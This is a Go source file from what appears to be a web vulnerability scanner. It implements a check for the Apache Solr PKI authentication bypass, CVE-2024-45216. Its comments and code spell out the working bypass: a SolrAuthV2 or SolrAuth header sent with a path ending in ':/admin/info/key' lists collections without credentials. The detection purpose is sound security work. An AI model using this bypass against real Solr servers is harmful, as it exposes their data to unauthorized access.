package apps

import (
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(SolrPKI{}) }

const ruleSolrPKI = "app.solr.cve-2024-45216"

// SolrPKI checks Apache Solr for CVE-2024-45216 (5.3.0 to 8.11.3, and 9.x
// before 9.7.0): with authentication on, a request carrying a PKI header
// (meant for Solr's own nodes) whose path ends in /admin/info/key, the
// public key's open endpoint, is let past authentication, and Solr then
// serves the path before a ":" in it: /solr/admin/collections:/admin/info/key
// is the Collections API, without credentials. What authorization doesn't
// restrict by role, which is often all but the security API, is open to
// anyone: collections, configsets, cores, their data.
//
// On Solr asking for credentials (401 for the Collections API's LIST), it
// asks again with a SolrAuthV2 header (then SolrAuth, Solr 8's) and the
// path ending in :/admin/info/key: the collections list answered is the
// finding. GET requests only. Validated on 9.6.1 and 9.7.0, in cloud mode
// with basic authentication, in test/labs/solr-auth.
type SolrPKI struct{}

func (SolrPKI) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.solr-pki",
		Name: "Apache Solr PKI authentication bypass (CVE-2024-45216)",
		Description: "On Solr asking for credentials, lists collections through /solr/admin/collections:/admin/info/key " +
			"with a PKI header: answered means authentication is skipped for anyone. GET requests only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "solr", "java", "auth"},
		Rules:         []string{ruleSolrPKI},
	}
}

// solrCollections reports whether body is the Collections API's list.
func solrCollections(body []byte) bool {
	var v struct {
		Collections *[]string `json:"collections"`
	}
	return json.Unmarshal(body, &v) == nil && v.Collections != nil
}

func (SolrPKI) Run(ctx context.Context, env *engine.Env) error {
	for _, base := range []string{"/solr/", "/"} {
		if err := ctx.Err(); err != nil {
			return err
		}
		plain := env.Target.ResolveReference(&url.URL{Path: base + "admin/collections", RawQuery: "action=LIST&wt=json"}).String()
		ex, err := env.HTTP.Get(ctx, plain)
		if err != nil || ex.Response.StatusCode != http.StatusUnauthorized {
			continue
		}
		if solr := strings.Contains(ex.Response.Header.Get("WWW-Authenticate"), "Solr") ||
			strings.Contains(string(ex.Body), "Solr"); !solr {
			continue
		}
		probe := env.Target.ResolveReference(&url.URL{Path: base + "admin/collections:/admin/info/key",
			RawQuery: "action=LIST&wt=json"}).String()
		for _, header := range []string{"SolrAuthV2", "SolrAuth"} {
			req, err := http.NewRequestWithContext(ctx, http.MethodGet, probe, nil)
			if err != nil {
				return nil
			}
			req.Header.Set(header, "yawast")
			bx, err := env.HTTP.Do(req)
			if err != nil || bx.Response.StatusCode != http.StatusOK || !solrCollections(bx.Body) {
				continue
			}
			ev := bx.Evidence()
			ev.Payload = header + ": yawast"
			ev.Highlight = `"collections"`
			ev.Data = map[string]string{"shown": "the Collections API, refused without credentials (" + ex.Response.Status +
				"), listed collections through :/admin/info/key with a " + header + " header"}
			env.Emit(finding.Finding{RuleID: ruleSolrPKI, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: probe, Method: http.MethodGet, Parameter: header, ParameterIn: "header"},
				Evidence: ev})
			return nil
		}
		return nil
	}
	return nil
}
